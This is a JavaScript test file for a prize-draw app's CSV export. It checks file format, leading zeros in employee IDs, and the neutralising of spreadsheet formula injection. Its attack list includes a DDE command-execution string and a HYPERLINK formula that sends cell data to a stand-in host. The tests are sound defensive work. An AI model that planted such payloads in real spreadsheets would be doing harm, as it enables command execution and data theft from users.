import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { CSV_BOM, drawsCsv, idCell, numberCell, peopleCsv, textCell, timeCell } from '../src/core/export.js';
import { createEvent, draw, hostView, lock, register, removeEntry, resolve } from '../src/core/state.js';

/** A small RFC 4180 reader, so tests see what a spreadsheet sees. */
function parseCsv(text) {
  const body = text.startsWith(CSV_BOM) ? text.slice(1) : text;
  const rows = [];
  let row = [];
  let cell = '';
  let quoted = false;
  for (let i = 0; i < body.length; i++) {
    const c = body[i];
    if (quoted) {
      if (c === '"' && body[i + 1] === '"') {
        cell += '"';
        i++;
      } else if (c === '"') quoted = false;
      else cell += c;
    } else if (c === '"') quoted = true;
    else if (c === ',') {
      row.push(cell);
      cell = '';
    } else if (c === '\r' && body[i + 1] === '\n') {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = '';
      i++;
    } else cell += c;
  }
  if (cell !== '' || row.length) {
    row.push(cell);
    rows.push(row);
  }
  return rows;
}

/** What a spreadsheet shows for one parsed cell: ="..." is a formula that yields its text, everything else is literal. */
const spreadsheetValue = (cell) => (/^="[0-9]{8}"$/.test(cell) ? cell.slice(2, -1) : cell);
const isFormula = (cell) => /^[=+\-@\t\r\uFF1D\uFF0B\uFF0D\uFF20]/.test(cell);

let clock = 1_700_000_000_000;
const now = () => (clock += 1000);
const seq = (v) => {
  let i = 0;
  return () => v[i++];
};
const must = (r) => {
  assert.equal(r.ok, true, JSON.stringify(r));
  return r;
};

function eventWith(people) {
  let s = must(createEvent({ id: 'ev12345678', now: now() })).state;
  people.forEach(([name, empId, division], i) => {
    s = must(register(s, { name, empId, division, deviceId: `dev${i}` }, { now: now(), entryId: `e${i}` })).state;
  });
  return s;
}

describe('file format', () => {
  test('UTF-8 with a byte order mark, CRLF line ends, and a header row', () => {
    const csv = peopleCsv(hostView(eventWith([['Mark Ross', '00002991', 'OR']])));
    assert.equal(csv[0], CSV_BOM);
    assert.ok(csv.endsWith('\r\n'));
    assert.ok(!/[^\r]\n/.test(csv), 'no bare line feeds');
    const rows = parseCsv(csv);
    assert.equal(rows.length, 2);
    assert.equal(rows[0][1], 'Name');
    assert.equal(rows[0][3], 'Employee ID');
  });

  test('every row has the same number of cells as the header', () => {
    const view = hostView(eventWith([['Mark, "the Mark" Ross', '00002991', 'OR'], ['Priya Nair', '00000042', 'CSSR']]));
    for (const rows of [parseCsv(peopleCsv(view)), parseCsv(drawsCsv(view))]) {
      assert.ok(rows.every((r) => r.length === rows[0].length));
    }
  });

  test('commas, quotes, accents and emoji survive a round trip', () => {
    const name = 'Zo\u00eb "Zee", O\u2019Brien \u{1F600}';
    const rows = parseCsv(peopleCsv(hostView(eventWith([[name, '00002991', 'OR']]))));
    assert.equal(rows[1][1], name);
  });

  test('an empty event is just the header', () => {
    const rows = parseCsv(peopleCsv(hostView(eventWith([]))));
    assert.equal(rows.length, 1);
    assert.equal(parseCsv(drawsCsv(hostView(eventWith([])))).length, 1);
  });
});

describe('Employee IDs keep their leading zeros', () => {
  test('written as a formula that yields text, and read back as exactly the 8 digits', () => {
    for (const id of ['00002991', '00000000', '00000042', '12345678', '00100200']) {
      assert.equal(idCell(id), `"=""${id}"""`);
      const rows = parseCsv(peopleCsv(hostView(eventWith([['Mark Ross', id, 'OR']]))));
      assert.equal(rows[1][3], `="${id}"`, 'the cell content a spreadsheet evaluates');
      assert.equal(spreadsheetValue(rows[1][3]), id);
      assert.equal(spreadsheetValue(rows[1][3]).length, 8);
    }
  });

  test('plain numbers would have lost the zeros: this is why it is a formula', () => {
    assert.equal(String(Number('00002991')), '2991');
    assert.notEqual(spreadsheetValue(parseCsv(peopleCsv(hostView(eventWith([['A', '00002991', 'OR']]))))[1][3]), '2991');
  });

  test('only exactly 8 digits as text can ever be written as an ID', () => {
    for (const bad of ['2991', '0000299', '000029911', '0000299a', '=1+1', '0000 2991', ' 00002991', '', null, undefined, 2991, 12345678, ['00002991'], { id: 1 }]) {
      assert.throws(() => idCell(bad), TypeError, String(bad));
    }
  });
});

describe('formula injection', () => {
  const attacks = [
    "=cmd|' /C calc'!A0",
    '=HYPERLINK("http://evil.example/?x="&A1,"click")',
    '+1+1',
    '-2+3',
    '@SUM(A1:A9)',
    '\t=1+1',
    '\r=1+1',
    '\uFF1D1+1', // full-width =
    '\uFF0B1+1', // full-width +
    '\uFF20SUM(1)', // full-width @
    ' =1+1',
    '\u00A0=1+1',
    '=',
    '+',
    '-',
    '@',
  ];

  test('every attack text is made inert', () => {
    for (const a of attacks) {
      const cell = parseCsv(`${textCell(a)}\r\n`)[0][0];
      assert.ok(!isFormula(cell), `still a formula: ${JSON.stringify(a)} -> ${JSON.stringify(cell)}`);
      assert.ok(cell.startsWith("'"), JSON.stringify(a));
      assert.equal(cell.slice(1), a, 'the original text is kept after the apostrophe');
    }
  });

  test('ordinary text is left exactly as it is', () => {
    for (const ok of ['Mark Ross', "O'Brien", 'a=b', 'x+y', 'Jean-Luc', 'name@example', '1=1', '\u00e9\u00e8', '', '#hashtag', '(555) 123']) {
      assert.equal(parseCsv(`${textCell(ok)}\r\n`)[0]?.[0] ?? '', ok);
    }
  });

  test('the whole file: attack names, divisions and reasons are inert in every cell except the ID formula', () => {
    let s = eventWith(attacks.slice(0, 5).map((a, i) => [a.replace(/\t|\r/g, ''), String(10000000 + i), 'OR']));
    s = must(removeEntry(s, { entryId: 'e1', reason: '=SUM(A1)' }, { now: now() })).state;
    s = must(lock(s, { now: now(), rng: seq([1, 0, 0, 0]) })).state;
    s = must(draw(s, { now: now(), rng: seq([0, 0, 0]) })).state;
    s = must(resolve(s, { resolution: 'no_show', reason: '@evil' }, { now: now() })).state;
    const view = hostView(s);
    for (const csv of [peopleCsv(view), drawsCsv(view)]) {
      for (const row of parseCsv(csv)) {
        for (const cell of row) {
          const v = /^="[0-9]{8}"$/.test(cell) ? '' : cell;
          assert.ok(!isFormula(v), `a live formula in the file: ${JSON.stringify(cell)}`);
        }
      }
    }
  });

  test('5,000 random hostile strings: always inert, always recoverable', () => {
    let seed = 42;
    const rnd = () => ((seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0) / 2 ** 32);
    const alphabet = ['=', '+', '-', '@', '\t', '\r', '\n', ',', '"', "'", ' ', '\u00A0', '\uFF1D', 'a', 'Z', '0', '\u00e9', '\u{1F600}', '|', '!', '(', ')', ';'];
    for (let i = 0; i < 5000; i++) {
      const s = Array.from({ length: Math.floor(rnd() * 12) }, () => alphabet[Math.floor(rnd() * alphabet.length)]).join('');
      const back = parseCsv(`${textCell(s)}\r\n`)[0]?.[0] ?? '';
      assert.ok(!isFormula(back), `formula: ${JSON.stringify(s)} -> ${JSON.stringify(back)}`);
      assert.ok(back === s || back === `'${s}`, `lost data: ${JSON.stringify(s)} -> ${JSON.stringify(back)}`);
    }
  });

  test('numbers and times can never carry text', () => {
    assert.equal(numberCell(7), '7');
    assert.equal(numberCell(null), '');
    assert.throws(() => numberCell('=1+1'), TypeError);
    assert.throws(() => numberCell(NaN), TypeError);
    assert.match(timeCell(1_700_000_000_000), /^"2023-11-14T22:13:20\.000Z"$/);
    assert.equal(timeCell(null), '');
  });
});

describe('the people sheet', () => {
  function played() {
    let s = eventWith([['Mark Ross', '00002991', 'OR'], ['Priya Nair', '00000042', 'CSSR'], ['Tom Baker', '12345678', 'Warehouse'], ['Lena Cho', '00100200', 'Inpatient']]);
    s = must(removeEntry(s, { entryId: 'e3', reason: 'Signed up twice' }, { now: now() })).state;
    s = must(lock(s, { now: now(), rng: seq([1, 0]) })).state;
    s = must(draw(s, { now: now(), rng: seq([0, 0, 0]) })).state;
    s = must(resolve(s, { resolution: 'confirmed' }, { now: now() })).state;
    return s;
  }

  test('registration order, wheel place only for people on the list, status in words, the removal reason', () => {
    const view = hostView(played());
    const rows = parseCsv(peopleCsv(view));
    assert.deepEqual(rows.slice(1).map((r) => r[1]), ['Mark Ross', 'Priya Nair', 'Tom Baker', 'Lena Cho']);
    assert.equal(rows[4][0], '', 'a removed person has no wheel place');
    assert.equal(rows[4][5], 'Removed');
    assert.equal(rows[4][6], 'Signed up twice');
    const places = rows.slice(1, 4).map((r) => Number(r[0])).sort();
    assert.deepEqual(places, [1, 2, 3]);
    const winner = rows.slice(1).find((r) => r[5] === 'Winner');
    assert.ok(winner);
    assert.equal(winner[8], '1', 'won draw number 1');
    assert.ok(rows.slice(1).filter((r) => r[5] === 'On the wheel').length === 2);
  });

  test('signed-up times are ISO 8601', () => {
    for (const r of parseCsv(peopleCsv(hostView(played()))).slice(1)) assert.match(r[7], /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z$/);
  });
});

describe('the draws sheet', () => {
  test('every draw with its result, the person\'s ID and the reason for a no-show', () => {
    let s = eventWith([['Mark Ross', '00002991', 'OR'], ['Priya Nair', '00000042', 'CSSR'], ['Tom Baker', '12345678', 'Warehouse']]);
    s = must(lock(s, { now: now(), rng: seq([2, 1]) })).state;
    const d1 = must(draw(s, { now: now(), rng: seq([0, 0, 0]) }));
    s = must(resolve(d1.state, { resolution: 'no_show', reason: 'Not in the room' }, { now: now() })).state;
    const d2 = must(draw(s, { now: now(), rng: seq([1, 0, 0]) }));
    s = d2.state; // left unsettled
    const rows = parseCsv(drawsCsv(hostView(s)));
    assert.equal(rows.length, 3);
    assert.deepEqual(rows[1].slice(0, 3), ['1', 'No-show', d1.draw.name]);
    assert.equal(rows[1][5], 'Not in the room');
    assert.match(rows[1][3], /^="[0-9]{8}"$/);
    assert.equal(rows[2][1], 'Not settled yet');
    assert.equal(rows[2][6], '2', 'two people were on the wheel for the second draw');
    assert.equal(rows[2][8], '', 'no settled time yet');
  });
});
